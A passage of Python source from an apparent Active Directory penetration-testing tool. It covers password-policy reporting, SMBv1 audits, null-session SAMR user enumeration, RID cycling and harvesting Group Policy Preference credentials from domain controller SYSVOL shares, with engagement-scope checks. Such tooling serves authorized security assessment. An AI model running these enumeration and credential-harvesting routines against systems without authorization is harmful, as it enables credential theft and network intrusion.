                telemetry.capture_exception(probe_exc)
                print_exception(exception=probe_exc)
                print_info_debug(
                    "[pass-pol] posture freshness guard skipped (non-fatal): "
                    f"{type(probe_exc).__name__}"
                )

        policy = getattr(
            get_posture(shell.domains_data, domain=domain),
            "password_policy",
            None,
        )
        if policy is None:
            print_error(
                "Could not read the domain password policy. Verify the "
                "credentials and domain controller reachability, then retry."
            )
            return

        _render_password_policy_table(shell, domain=domain, policy=policy)
        _record_password_policy_finding(shell, domain=domain, policy=policy)
    except Exception as e:
        telemetry.capture_exception(e)
        print_error("Error reading the domain password policy.")
        print_exception(show_locals=False, exception=e)


def _password_policy_detail_dict(policy: Any) -> dict[str, Any]:
    """Return the technical-report ``details`` mapping for a policy snapshot.

    Keys mirror the previously-parsed fields so downstream report consumers and
    the ingestion layer keep the same contract after the native migration.
    """
    return {
        "minimum_password_length": policy.min_length,
        "complexity_enabled": bool(policy.require_complexity),
        "password_history_length": policy.password_history_length,
        "minimum_password_age_days": policy.minimum_password_age_days,
        "maximum_password_age_days": policy.max_age_days,
        "account_lockout_threshold": policy.lockout_threshold,
        "lockout_threshold_known": True,
        "lockout_enforced": bool(policy.lockout_enabled),
        "reset_account_lockout_counter_minutes": policy.lockout_window_minutes,
        "locked_account_duration_minutes": policy.lockout_duration_minutes,
        "source": policy.source,
    }


def _format_password_policy_rows(policy: Any) -> list[tuple[str, str]]:
    """Return ``(setting, value)`` display rows for a password policy snapshot."""

    def _days(value: Any) -> str:
        if value is None:
            return "Not read"
        return f"{value} day{'s' if value != 1 else ''}"

    def _minutes(value: Any) -> str:
        if value is None:
            return "Not read"
        return f"{value} minute{'s' if value != 1 else ''}"

    max_age = "Never expires" if policy.max_age_days is None else _days(policy.max_age_days)

    if not policy.lockout_threshold:
        lockout_threshold = "Disabled (0)"
    else:
        lockout_threshold = (
            f"{policy.lockout_threshold} attempt"
            f"{'s' if policy.lockout_threshold != 1 else ''}"
        )

    if policy.lockout_duration_minutes is None:
        lockout_duration = "Not read"
    elif policy.lockout_duration_minutes == 0:
        lockout_duration = "Admin unlock only"
    else:
        lockout_duration = _minutes(policy.lockout_duration_minutes)

    if policy.password_history_length is None:
        history = "Not read"
    else:
        history = (
            f"{policy.password_history_length} password"
            f"{'s' if policy.password_history_length != 1 else ''} remembered"
        )

    return [
        ("Minimum password length", f"{policy.min_length} characters"),
        ("Password complexity", "Enabled" if policy.require_complexity else "Disabled"),
        ("Password history length", history),
        ("Minimum password age", _days(policy.minimum_password_age_days)),
        ("Maximum password age", max_age),
        ("Account lockout threshold", lockout_threshold),
        ("Reset lockout counter after", _minutes(policy.lockout_window_minutes)),
        ("Locked account duration", lockout_duration),
    ]


def _render_password_policy_table(shell: Any, *, domain: str, policy: Any) -> None:
    """Render the domain password policy as a branded Rich table."""
    _ = shell  # console resolved via the shared helper (auto-mirrors to telemetry)
    marked_domain = mark_sensitive(domain, "domain")
    table = Table(show_header=True, header_style=f"bold {BRAND_COLORS['info']}")
    table.add_column("Setting", style="bold")
    table.add_column("Value")
    for setting, value in _format_password_policy_rows(policy):
        table.add_row(setting, value)
    print_panel_with_table(
        table,
        title=f"Domain Password Policy · {marked_domain}",
        border_style=BRAND_COLORS["info"],
    )


def _record_password_policy_finding(
    shell: Any,
    *,
    domain: str,
    policy: Any,
) -> None:
    """Persist password policy evidence into the technical report.

    The ``policy`` is a ``PasswordPolicySnapshot`` read from the native posture
    system. A plaintext summary is written to ``ldap/pass_policy.log`` so the
    finding still references a reviewable evidence artifact.
    """
    details = _password_policy_detail_dict(policy)

    try:
        from adscan_core.reporting.technical_report import record_technical_finding
        from adscan_internal.workspaces.subpaths import domain_path

        workspace_cwd = shell._get_workspace_cwd()
        ldap_dir = domain_path(workspace_cwd, shell.domains_dir, domain, "ldap")
        os.makedirs(ldap_dir, exist_ok=True)
        artifact_path = os.path.join(ldap_dir, "pass_policy.log")
        try:
            summary_lines = [
                f"{setting}: {value}"
                for setting, value in _format_password_policy_rows(policy)
            ]
            with open(artifact_path, "w", encoding="utf-8") as fh:
                fh.write("\n".join(summary_lines) + "\n")
        except Exception as write_exc:  # noqa: BLE001 - evidence is best-effort
            telemetry.capture_exception(write_exc)
            print_exception(exception=write_exc)

        record_technical_finding(
            shell,
            domain,
            key="password_policy",
            value=True,
            details=details,
            evidence=[
                {
                    "type": "artifact",
                    "summary": "Domain password policy (native posture read)",
                    "artifact_path": artifact_path,
                }
            ],
        )
    except Exception as exc:  # pragma: no cover
        if not handle_optional_report_service_exception(
            exc,
            action="Technical finding sync",
            debug_printer=print_warning_debug,
            prefix="[pass-pol]",
        ):
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            print_warning_debug(
                f"[pass-pol] Failed to persist technical finding: {type(exc).__name__}: {exc}"
            )


def run_pass_policy(shell: Any, *, domain: str) -> None:
    """Display the default domain password policy from ADscan's posture data.

    This encapsulates the ``do_password_policy`` REPL command's logic. The
    policy is read from the native posture system (LDAP), not a subprocess tool.
    """
    domain_creds = (
        shell.domains_data.get(domain, {}) if hasattr(shell, "domains_data") else {}
    )
    username = domain_creds.get("username")
    if not username:
        marked_domain = mark_sensitive(domain, "domain")
        print_error(
            f"Missing credentials for {marked_domain}. Cannot read the password policy."
        )
        return

    marked_domain = mark_sensitive(domain, "domain")
    print_info_verbose(f"Displaying password policy for domain {marked_domain}")
    execute_password_policy(shell, domain=domain)


async def _probe_smbv1_hosts(
    hosts: list[str],
    *,
    timeout: float | None = None,
    concurrency: int | None = None,
    admit: Any = None,
) -> list[str]:
    """Return the subset of ``hosts`` that answer a raw SMBv1 negotiate.

    Bounded-concurrency native sweep using ``smb_collector.smb1_probe`` — the
    same NT LM 0.12 negotiate NetExec used, with no subprocess. Never raises;
    a host that errors or times out is simply treated as not SMBv1-enabled.

    ``admit`` is the engagement scope's per-host check (``host_contact_gate``),
    asked right before each host's probe: a host it keeps out is not probed.
    """
    import asyncio

    from adscan_core.scan_pacing import active_pacing, component_pacing
    from adscan_core.scan_pacing.pacing_runtime import active_runtime
    from adscan_internal.services.collector.smb_collector import smb1_probe

    # Unset values come from the scan pacing (``probe.smb_negotiate``: 64 / 10 s).
    pacing = component_pacing(active_pacing(), "probe.smb_negotiate")
    timeout = pacing["timeout_s"] if timeout is None else timeout
    runtime = active_runtime()
    sem = runtime.semaphore(pacing["concurrency"] if concurrency is None else concurrency)

    async def _one(host: str) -> str | None:
        async with sem:
            if admit is not None and not await asyncio.to_thread(admit, host):
                return None
            await runtime.before_op(host)
            try:
                return host if await smb1_probe(host, timeout=timeout) else None
            except Exception:  # noqa: BLE001 — a probe failure is "not SMBv1"
                return None

    results = await asyncio.gather(*[_one(h) for h in hosts])
    return [h for h in results if h]


def _collect_smbv1_hosts_from_graph(
    shell: Any, *, domain: str
) -> tuple[list[str], list[str]] | None:
    """Return ``(all_probed_hosts, smbv1_enabled_hosts)`` from the collector graph.

    The native SMB collector's per-host negotiate already probes SMBv1 (persisted
    as the ``smb_v1`` Computer-node property) — so prefer that already-collected
    data over a fresh live sweep (the collector gathers this for every reachable
    host in one pass). Returns ``None`` when no host inventory carries SMB posture
    yet (graph missing / no Computer node has an ``smb_v1`` property), so the
    caller falls back to a live probe.
    """
    from adscan_internal.services.attack_graph_service import load_attack_graph

    graph = load_attack_graph(shell, domain)
    nodes = graph.get("nodes") if isinstance(graph, dict) else None
    if not isinstance(nodes, dict):
        return None

    all_hosts: list[str] = []
    vulnerable_hosts: list[str] = []
    probed_any = False
    for node in nodes.values():
        if not isinstance(node, dict):
            continue
        if str(node.get("kind") or "").strip().lower() != "computer":
            continue
        props = node.get("properties")
        props = props if isinstance(props, dict) else {}
        if "smb_v1" not in props:
            continue  # this host was not SMB-probed by the collector
        probed_any = True
        host = str(node.get("name") or props.get("samaccountname") or "").strip()
        if not host:
            continue
        all_hosts.append(host)
        if props.get("smb_v1"):
            vulnerable_hosts.append(host)

    if not probed_any:
        return None
    return all_hosts, vulnerable_hosts


def _record_smbv1_audit(
    shell: Any, *, domain: str, all_hosts: list[str], vulnerable_hosts: list[str]
) -> None:
    """Classify DC/non-DC, write artifact files, record + render the SMBv1 finding."""
    try:
        dc_hosts: list[str] = []
        non_dc_hosts: list[str] = []
        for host in vulnerable_hosts:
            is_dc = False
            if hasattr(shell, "is_computer_dc"):
                try:
                    is_dc = bool(shell.is_computer_dc(domain, host))
                except Exception as exc:  # pragma: no cover
                    if not handle_optional_report_service_exception(
                        exc,
                        action="Technical finding sync",
                        debug_printer=print_info_debug,
                        prefix="[smb-null]",
                    ):
                        telemetry.capture_exception(exc)
                        print_exception(exception=exc)
            if is_dc:
                dc_hosts.append(host)
            else:
                non_dc_hosts.append(host)

        summary = {
            "all_computers": all_hosts or None,
            "dcs": dc_hosts or None,
            "non_dcs": non_dc_hosts or None,
            # The native negotiate probe yields a boolean per host, not the
            # per-host banner rows the old nxc parser produced.
            "entries": None,
            "count": len(vulnerable_hosts),
            "domain_controller_count": len(dc_hosts),
            "non_domain_controller_count": len(non_dc_hosts),
        }

        smb_dir = domain_path(
            shell._get_workspace_cwd(), shell.domains_dir, domain, "smb"
        )
        os.makedirs(smb_dir, exist_ok=True)
        vulnerable_file = os.path.join(smb_dir, "smbv1_enabled.txt")
        vulnerable_dcs_file = os.path.join(smb_dir, "smbv1_enabled_dcs.txt")
        vulnerable_non_dcs_file = os.path.join(smb_dir, "smbv1_enabled_non_dcs.txt")
        for path, hosts in (
            (vulnerable_file, vulnerable_hosts),
            (vulnerable_dcs_file, dc_hosts),
            (vulnerable_non_dcs_file, non_dc_hosts),
        ):
            with open(path, "w", encoding="utf-8") as handle:
                if hosts:
                    handle.write("\n".join(hosts) + "\n")

        value_to_store = {
            "all_computers": vulnerable_hosts or None,
            "dcs": dc_hosts or None,
            "non_dcs": non_dc_hosts or None,
        }
        shell.update_report_field(domain, "smbv1_enabled", value_to_store)
        _record_smbv1_finding(
            shell, domain=domain, parsed=summary, smbv1_hosts=vulnerable_hosts
        )
        _render_smbv1_summary(domain, summary)
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_error("Error executing NetExec SMBv1 audit.")
        print_exception(show_locals=False, exception=exc)


def execute_smbv1_audit(shell: Any, *, domain: str, targets_file: str) -> None:
    """Probe SMBv1 exposure natively across ``targets_file`` hosts and record it.

    Live-probe fallback used only when the native SMB collector has not yet
    gathered SMBv1 posture for the hosts (see ``_collect_smbv1_hosts_from_graph``).
    """
    from adscan_internal.services.async_bridge import run_async_sync

    try:
        with open(targets_file, encoding="utf-8") as handle:
            all_hosts = [
                line.strip()
                for line in handle
                if line.strip() and not line.strip().startswith("#")
            ]
    except OSError:
        all_hosts = []
    all_hosts = _smb_hosts_in_scope(
        shell, all_hosts, domain=domain, surface="smbv1_audit", what="SMBv1 audit"
    )

    # Asked again per host, right before its probe (the list above is from the
    # start of the audit). A host kept out was not probed: it is dropped from
    # the audited set, so it is never recorded as "SMBv1 not enabled".
    audit_gate = host_contact_gate(
        shell,
        all_hosts,
        surface="smbv1_audit",
        what="SMBv1 audit",
        domain=str(domain or "").strip() or None,
    )
    vulnerable_hosts = run_async_sync(_probe_smbv1_hosts(all_hosts, admit=audit_gate.admits))
    all_hosts = _without_held_hosts(all_hosts, audit_gate)
    _record_smbv1_audit(
        shell, domain=domain, all_hosts=all_hosts, vulnerable_hosts=vulnerable_hosts
    )


def run_smbv1_audit(shell: Any, *, domain: str) -> None:
    """Audit SMBv1 exposure for a domain.

    Prefers the SMBv1 posture the native SMB collector already gathered (the
    ``smb_v1`` Computer-node property); only when no host inventory carries that
    data does it fall back to a live per-host negotiate sweep over the resolved
    target scope.
    """
    graph_data = _collect_smbv1_hosts_from_graph(shell, domain=domain)
    if graph_data is not None:
        all_hosts, vulnerable_hosts = graph_data
        marked_domain = mark_sensitive(domain, "domain")
        print_info(
            f"SMBv1 posture from the native SMB collector for domain {marked_domain} "
            f"({len(all_hosts)} probed host(s), {len(vulnerable_hosts)} SMBv1-enabled)."
        )
        _record_smbv1_audit(
            shell,
            domain=domain,
            all_hosts=all_hosts,
            vulnerable_hosts=vulnerable_hosts,
        )
        return

    workspace_dir = getattr(shell, "current_workspace_dir", None) or os.getcwd()
    domain_data = shell.domains_data.get(domain, {})
    scope_preference = resolve_domain_service_scope_preference(
        shell,
        workspace_dir=workspace_dir,
        domains_dir=shell.domains_dir,
        domain=domain,
        service="smb",
        domain_data=domain_data,
        prompt_title="Choose the target scope for SMB multi-host checks:",
    )
    targets_file, source = resolve_domain_service_target_file(
        workspace_dir,
        shell.domains_dir,
        domain,
        service="smb",
        domain_data=domain_data,
        scope_preference=scope_preference,
    )
    if not targets_file:
        marked_domain = mark_sensitive(domain, "domain")
        print_error(f"No host targets are available for domain {marked_domain}.")
        return

    targeting_notice = consume_service_targeting_fallback_notice(
        shell,
        workspace_dir=workspace_dir,
        domains_dir=shell.domains_dir,
        domain=domain,
        service="smb",
        source=source,
    )
    if targeting_notice:
        print_info(targeting_notice)

    marked_domain = mark_sensitive(domain, "domain")
    print_info(f"Auditing SMBv1 exposure in domain {marked_domain}")
    print_info_debug(
        f"[smb] using domain target file source={source} "
        f"for {marked_domain}: {mark_sensitive(targets_file, 'path')}"
    )
    print_info(
        f"SMBv1 audit scope: {mark_sensitive(source, 'detail')} "
        f"({count_target_file_entries(targets_file)} target(s))"
    )
    execute_smbv1_audit(shell, domain=domain, targets_file=targets_file)


def run_smb_scan(shell: Any, *, domain: str) -> None:
    """Perform the unauthenticated SMB scan steps for a domain."""
    if shell._is_ctf_domain_pwned(domain):
        return

    from adscan_internal import print_operation_header

    pdc = shell.domains_data.get(domain, {}).get("pdc", "N/A")
    print_operation_header(
        "Unauthenticated SMB Scan",
        details={
            "Domain": domain,
            "PDC": pdc,
            "Operations": "RID Cycling, Guest Session",
        },
        icon="🔒",
    )
    if not os.path.exists(domain_relpath(shell.domains_dir, domain, "smb")):
        os.makedirs(domain_relpath(shell.domains_dir, domain, "smb"), exist_ok=True)
    print_info_verbose(
        "[smb] Null session probe handled by native unauth sweep — skipping legacy path."
    )
    shell.do_rid_cycling(domain)
    shell.do_smb_guest_shares(domain)


def run_smb_null_enum_users(shell: Any, *, domain: str) -> None:
    """Create a domain users list via native SAMR over a null SMB session.

    Migrated from netexec ``smb --users -u '' -p ''`` to native SAMR. The
    output users.txt is written via the same shell helpers as the legacy
    path, so downstream consumers (spraying, ASREP, etc.) are unaffected.
    """

    from adscan_internal.services.unauth_enrichment_service import (
        _open_null_smb_connection,
    )
    from adscan_internal.services.native_samr_service import (
        enumerate_samr_users_via,
    )

    marked_domain = mark_sensitive(domain, "domain")
    domain_data = shell.domains_data.get(domain, {}) or {}
    pdc = str(domain_data.get("pdc") or "").strip()
    if not pdc:
        print_error(
            f"PDC missing for domain {marked_domain}; cannot enumerate SMB users."
        )
        return

    print_info("Creating a SMB user list (native SAMR null session)")

    async def _run() -> tuple[list, str, str | None]:
        connection = await _open_null_smb_connection(pdc, 30)
        async with connection:
            _, login_err = await connection.login()
            if login_err is not None:
                raise login_err
            return await enumerate_samr_users_via(
                connection, domain_hint=domain, max_users=10000
            )

    try:
        samr_users, status, error = run_on_new_loop(_run())
    except Exception as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_error(f"Error enumerating SMB users in domain {marked_domain}: {exc}")
        return

    if status == "denied":
        print_warning(
            f"SAMR null-session user enumeration denied on {marked_domain}. "
            f"Detail: {error or '-'}"
        )
        return
    if status == "error":
        print_error(
            f"SAMR null-session user enumeration failed on {marked_domain}: {error or '-'}"
        )
        return

    users = [u.username for u in samr_users if u.username]

    try:
        log_dir = domain_path(
            shell._get_workspace_cwd(), shell.domains_dir, domain, "smb"
        )
        os.makedirs(log_dir, exist_ok=True)
        with open(os.path.join(log_dir, "users_null.log"), "w", encoding="utf-8") as fh:
            fh.write("\n".join(users) + ("\n" if users else ""))
    except Exception as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_info_debug(f"[smb-null-users] failed to persist users_null.log: {exc}")

    shell._write_user_list_file(
        domain,
        "users.txt",
        users,
        merge_existing=True,
        update_source="SMB user enumeration",
    )
    shell._postprocess_user_list_file(
        domain,
        "users.txt",
        source="smb_users",
    )


def run_rid_cycling_local(shell: Any, *, domain: str) -> None:
    """Run RID cycling with --local-auth."""
    print_info("Checking RID cycling for local session")
    print_info_debug("Native LSARPC RID cycling · local-auth · RID 500..2000")
    execute_smb_rid_cycling(shell, domain=domain, rid_max=2000, local_auth=True)


def _resolve_smb_auth_for_domain(shell: Any, domain: str) -> tuple[str, str | None]:
    """Resolve SMB auth type + NetExec auth string for a domain."""
    domain_data = shell.domains_data.get(domain, {})
    auth_value = str(domain_data.get("auth") or "unauth").strip().lower()
    if auth_value in {"auth", "pwned"}:
        username = domain_data.get("username")
        password = domain_data.get("password")
        if username and password:
            return auth_value, shell.build_auth_nxc(username, password, domain)
        return auth_value, None
    return auth_value, None


def _ensure_domain_smb_log_path(shell: Any, domain: str, filename: str) -> str:
    """Ensure the SMB log directory exists for a domain and return a relative log path."""
    workspace_cwd = shell._get_workspace_cwd()
    smb_dir_abs = domain_path(workspace_cwd, shell.domains_dir, domain, "smb")
    os.makedirs(smb_dir_abs, exist_ok=True)
    return domain_relpath(shell.domains_dir, domain, "smb", filename)


def _resolve_dc_targets_for_gpp(shell: Any, target_domain: str) -> list[str]:
    """Operator-facing list of DCs to scan for GPP (one entry per distinct DC).

    Thin display wrapper over the DC-target SSOT
    :func:`resolve_dc_connect_targets`; kept as a ``list[str]`` so header/summary
    call sites render one deduped label per DC (PDC first).
    """
    from adscan_internal.services.host_address_resolver import (
        resolve_dc_connect_targets,
    )

    return [
        t.display for t in resolve_dc_connect_targets(shell, domain=target_domain)
    ]


def _load_gpp_ip_hostname_inventory(shell: Any, domain: str) -> dict | None:
    """Load the workspace IP->hostname inventory for one domain, if available.

    Used to promote a raw-IP DC target to its FQDN so Kerberos service tickets
    bind to ``cifs/<fqdn>`` rather than the rejected ``cifs/<ip>``. Best-effort.
    """
    workspace_dir = getattr(shell, "current_workspace_dir", None) or ""
    domains_dir = getattr(shell, "domains_dir", None) or ""
    if not workspace_dir or not domains_dir:
        return None
    try:
        from adscan_internal.services.kerberos_hostname_inventory import (
            load_workspace_ip_hostname_inventory,
        )

        return (
            load_workspace_ip_hostname_inventory(
                workspace_dir=workspace_dir,
                domains_dir=domains_dir,
                domain=domain,
            )
            or None
        )
    except Exception:  # noqa: BLE001 - inventory is best-effort
        return None


def _gpp_target_unreachable(exc: BaseException) -> bool:
    """Return whether *exc* means the DC was UNREACHABLE (vs a definitive answer).

    SYSVOL/NETLOGON (and the FRS staging shares) are replicated, so GPP content is
    identical on every DC — one reachable DC is sufficient. We therefore fall through
    to the next DC ONLY when the current one is unreachable (connect refused, timeout,
    no route, name-resolution failure). Any answer we actually got from a reachable DC
    — access denied, or a successful walk — is definitive and terminal.
    """
    import errno as _errno

    if isinstance(
        exc,
        (ConnectionRefusedError, ConnectionResetError, TimeoutError),
    ):
        return True
    if isinstance(exc, OSError) and exc.errno in {
        _errno.ECONNREFUSED,
        _errno.EHOSTUNREACH,
        _errno.ENETUNREACH,
        _errno.ETIMEDOUT,
        _errno.ECONNRESET,
    }:
        return True
    text = str(exc).lower()
    markers = (
        "connect call failed",
        "connection refused",
        "timed out",
        "timeout",
        "no route to host",
        "host unreachable",
        "network is unreachable",
        "name or service not known",
        "temporary failure in name resolution",
        "getaddrinfo",
        "smbconnectionerror",
        "connection error",
    )
    return any(marker in text for marker in markers)


async def _harvest_gpp_for_domain(
    shell: Any, *, target_domain: str, timeout_per_target: int = 120
):
    """Harvest GPP credentials and record what the hunt read (its gap included).

    The single seam of the authenticated GPP hunt: whatever the walk returns
    (a definitive walk, a walk a budget cut short, a denial, no reachable or
    in-scope domain controller) is recorded on the ``hunt.gpp`` family by
    ``observe_gpp_hunt``, so a GPP finding of an earlier run never reads as
    fixed on a walk that did not read the policy files. See
    :func:`_harvest_gpp_walk` for the walk itself.
    """
    from adscan_internal.services.engagement.source_gap_observations import (  # noqa: PLC0415
        observe_gpp_hunt,
    )

    result = await _harvest_gpp_walk(
        shell, target_domain=target_domain, timeout_per_target=timeout_per_target
    )
    observe_gpp_hunt(shell, target_domain, result)
    # The same SYSVOL pass read each GPO's Group Policy refresh settings from its
    # Registry.pol; stamp them onto the GPO nodes so the GPOImmediateTask executor's
    # window derivation and the report read one persisted fact (best-effort).
    try:
        from adscan_internal.services.gpo_refresh_window import (  # noqa: PLC0415
            persist_gpo_refresh_settings,
        )

        persist_gpo_refresh_settings(
            shell, target_domain, getattr(result, "refresh_settings_by_gpo", {}) or {}
        )
    except Exception as exc:  # noqa: BLE001
        print_exception(exception=exc)
    return result


async def _harvest_gpp_walk(
    shell: Any, *, target_domain: str, timeout_per_target: int = 120
):
    """Harvest GPP credentials from the FIRST reachable DC of ``target_domain``.

    SYSVOL/NETLOGON (and the legacy FRS staging shares) are REPLICATED, so the GPP
    files (``Groups.xml`` cpassword, ``Registry.xml`` autologon) are identical on
    every DC — walking all of them re-reads the same content and multiplies OPSEC
    noise (adscan-ad-constraints §11). So this walks the PDC first (GPO edits land on
    the PDC Emulator by default, the freshest if replication lags) and STOPS at the
    first DC that answers; it iterates to the next DC ONLY as a reachability fallback
    (the preferred DC is down/unreachable, e.g. a dead ``dc-corp-03``).

    Each DC target is built through the DC-target SSOT
    :func:`resolve_dc_connect_targets` — connect to the DC's reachable IP, present a
    ``cifs/<its-own-FQDN>`` service ticket (never the PDC's FQDN, never an IP), one
    deduplicated entry per DC. Auth mode is auto-resolved from ``domains_data``:
    authenticated creds when available (with NTLM->Kerberos fallback via
    ``smb_machine_with_fallback``), null session otherwise.

    Returns a :class:`GPPHarvestResult`. Failure (``status="error"``) is reported ONLY
    when NO DC was reachable at all — a data gap, distinct from a reachable DC that
    denied access.
    """
    import asyncio  # noqa: PLC0415

    from adscan_internal.services.gpp_credential_harvester import (
        GPPHarvestResult,
        harvest_gpp_on_connection,
    )
    from adscan_internal.services.host_address_resolver import (
        DCConnectTarget,
        resolve_dc_connect_targets,
    )
    from adscan_internal.services.smb_transport import (
        SMBConfig,
        smb_machine_with_fallback,
    )
    from adscan_internal.services.unauth_enrichment_service import (
        _open_null_smb_connection,
    )

    # SSOT: PDC-first, one deduped target per DC, each with its OWN FQDN as SPN.
    targets = resolve_dc_connect_targets(shell, domain=target_domain)
    # Engagement scope: a domain controller the scope excludes is never walked.
    # What is opened is the SYSVOL share (the walk below judges each root for
    # the share it is on), so a domain controller the scope keeps to directory
    # reads is still checked.
    _resolved_dc_count = len(targets)
    prepare_targets_for_scope(
        shell,
        targets,
        key=lambda target: target.spn_fqdn or target.connect_ip,
        address=lambda target: target.connect_ip,
        domain=target_domain,
    )
    targets = partition_targets_in_scope(
        shell,
        targets,
        key=lambda target: target.spn_fqdn or target.connect_ip,
        address=lambda target: target.connect_ip,
        contact=Contact("smb", share="SYSVOL"),
        surface="gpp_sysvol_harvest",
        what="Group Policy credential check",
        domain=target_domain,
    ).allowed
    _all_dcs_outside_scope = bool(_resolved_dc_count) and not targets
    base_cfg = _smb_config_for_auth(shell, target_domain)

    from adscan_internal.models.domain import resolve_dc_ip
    from adscan_internal.services.domain_posture import get_posture
    from adscan_internal.services.kerberos_spn_resolution import (
        resolve_spn_or_decide_ntlm,
    )

    _domains_data = getattr(shell, "domains_data", None) or {}
    _domain_entry = _domains_data.get(target_domain) or {}
    try:
        _gpp_posture = get_posture(_domains_data, domain=target_domain)
    except Exception:  # noqa: BLE001 - posture read is best-effort
        _gpp_posture = None
    _gpp_inventory = _load_gpp_ip_hostname_inventory(shell, target_domain)
    _domain_dc_ip = None
    try:
        _domain_dc_ip = resolve_dc_ip(_domain_entry)
    except Exception:  # noqa: BLE001
        _domain_dc_ip = None

    async def _harvest_one(target: DCConnectTarget) -> tuple[GPPHarvestResult, bool]:
        """Harvest one DC. Returns ``(result, reachable)``.

        ``reachable`` is False only when the DC could not be contacted (so the
        caller falls through to the next DC); a reachable DC — walked or
        access-denied — is a definitive, terminal answer.
        """
        connect_ip = target.connect_ip
        try:
            if base_cfg is not None:
                # ``smb_machine_with_fallback`` owns the NTLM -> Kerberos retry; the
                # harvester only needs the raw ``connection`` exposed by the
                # SMBMachine. Connect to THIS DC's reachable IP and present a service
                # ticket for THIS DC's OWN FQDN (``cifs/<fqdn>``) — never the PDC's
                # FQDN (the multi-DC ``KRB_ERR_GENERIC`` / ``0xC000006A`` rejection)
                # and never an IP. ``is_dc_target=False`` honours the per-DC FQDN the
                # SSOT already resolved; the domain-wide ``resolve_dc_fqdn`` (PDC)
                # path is not consulted for a specific DC.
                _res = resolve_spn_or_decide_ntlm(
                    target_host=target.spn_fqdn or connect_ip,
                    domain=target_domain,
                    domains_data=_domains_data,
                    ip_hostname_inventory=_gpp_inventory,
                    resolver_ip=connect_ip,
                    posture_snapshot=_gpp_posture,
                    is_dc_target=False,
                )
                _spn_host = (
                    _res.spn_host
                    if _res.kerberos_viable and _res.spn_host
                    else (target.spn_fqdn or base_cfg.target_hostname or connect_ip)
                )
                cfg = SMBConfig(
                    target_ip=connect_ip,
                    target_hostname=_spn_host,
                    domain=base_cfg.domain,
                    username=base_cfg.username,
                    password=base_cfg.password,
                    nt_hash=base_cfg.nt_hash,
                    auth_domain=base_cfg.auth_domain,
                    # KDC is this DC. resolve_dc_ip is the realm DC and only used
                    # as a last resort so we never hit a non-KDC.
                    kdc_ip=connect_ip or _domain_dc_ip or base_cfg.kdc_ip,
                    timeout=base_cfg.timeout,
                    posture_snapshot=_gpp_posture,
                )
                async with smb_machine_with_fallback(cfg) as machine:
                    return (
                        await harvest_gpp_on_connection(
                            machine.connection,
                            domain=target_domain,
                            timeout=timeout_per_target,
                        ),
                        True,
                    )

            connection = await _open_null_smb_connection(connect_ip, 30)
            async with connection:
                _, login_err = await connection.login()
                if login_err is not None:
                    r = GPPHarvestResult(
                        status="denied", error=f"{target.display}: {login_err}"
                    )
                    r.targets_walked.append(target.display)
                    return r, True
                return (
                    await harvest_gpp_on_connection(
                        connection,
                        domain=target_domain,
                        timeout=timeout_per_target,
                    ),
                    True,
                )
        except Exception as exc:  # noqa: BLE001
            reachable = not _gpp_target_unreachable(exc)
            if reachable:
                # A definitive failure from a reachable DC — surface the traceback.
                telemetry.capture_exception(exc)
                print_exception(exception=exc)
            else:
                # Expected: this DC is down; we fall through to the next one.
                print_info_debug(
                    f"[gpp] DC {target.display} unreachable, trying next DC: {exc}"
                )
            r = GPPHarvestResult(status="error", error=f"{target.display}: {exc}")
            r.targets_walked.append(target.display)
            return r, reachable

    aggregate = GPPHarvestResult()
    if not targets:
        aggregate.status = "skipped"
        aggregate.error = (
            "not checked: every domain controller is excluded from the engagement scope"
            if _all_dcs_outside_scope
            else "no DC targets resolved"
        )
        return aggregate

    # The domain controllers passed the scope above. Each is asked about again
    # right before its SYSVOL is opened (the next one is only tried when the
    # one before it did not answer, which can be minutes later).
    gpp_gate = host_contact_gate(
        shell,
        targets,
        surface="gpp_sysvol_harvest",
        what="Group Policy credential check",
        key=lambda target: target.spn_fqdn or target.connect_ip,
        address=lambda target: target.connect_ip,
        domain=target_domain,
        contact=Contact("smb", share="SYSVOL"),
    )
    any_reachable = False
    contacted = 0
    for target in targets:
        if not await asyncio.to_thread(gpp_gate.admits, target):
            continue
        contacted += 1
        result, reachable = await _harvest_one(target)
        aggregate.merge(result)
        if reachable:
            # Reachable DC = definitive answer. GPP content is replicated, so the
            # other DCs would only re-read identical files — stop here.
            any_reachable = True
            break

    if not contacted:
        # The scope kept every domain controller out since the list was built:
        # nothing was opened, so this is neither "unreachable" nor "denied".
        aggregate.status = "skipped"
        aggregate.error = (
            "not checked: every domain controller is excluded from the engagement scope"
        )
        return aggregate
    if not any_reachable:
        # Every DC was unreachable — an honest data gap, not "access denied".
        aggregate.status = "error"
        if not aggregate.error:
            aggregate.error = "no domain controller was reachable"
    if not aggregate.targets_walked:
        aggregate.targets_walked = [t.display for t in targets]
    return aggregate


def _print_gpp_coverage_summary(
    *, label: str, result, requested_targets: list[str]
) -> None:
    """Print a one-line coverage summary so the operator sees what was walked.

    Useful when nothing is found — without this the operator can't tell
    whether SYSVOL was actually readable or whether every share denied.
    Coverage gaps explain "no findings" better than a bare "not found"
    message and hint at retrying with higher-privilege creds.
    """
    from adscan_internal.services.gpp_credential_harvester import (
        DEFAULT_GPP_SHARES,
    )

    shares_walked = result.shares_walked or []
    shares_total = len(DEFAULT_GPP_SHARES)
    targets_total = len(requested_targets) or len(result.targets_walked or [])
    targets_walked = len(result.targets_walked or [])

    if shares_walked:
        walked_str = ", ".join(shares_walked)
        print_info_verbose(
            f"[{label}] coverage — "
            f"{targets_walked}/{targets_total} DC(s) walked, "
            f"{len(shares_walked)}/{shares_total} share(s) readable: {walked_str}"
        )
    else:
        print_info_verbose(
            f"[{label}] coverage — no shares readable on any DC; "
            f"GPP files cannot be inspected with the current credentials."
        )


def _synthesize_netexec_autologin_stdout(pdc: str, autologin_leaks: list) -> str:
    """Build NetExec-shaped autologin output for ``execute_netexec_gpp``.

    The canonical credential ingestion pipeline parses NetExec's
    ``-M gpp_autologin`` output via
    :func:`parse_netexec_gpp_autologin_credentials`. Reproduce that exact
    line shape so the native harvester plugs into the existing pipeline
    without changing the consumer.
    """
    # IMPORTANT: the execute_netexec_gpp consumer detects findings via substring
    # search: "found" in output AND ("autologon"/"autologin" in output). The
    # header and negative-case lines must NOT trigger that combination when
    # autologin_leaks is empty — otherwise execute_netexec_gpp marks the report
    # as "gpp_autologin = True" with zero credentials (false positive).
    # The [+] positive lines deliberately keep "Found credentials in" and the
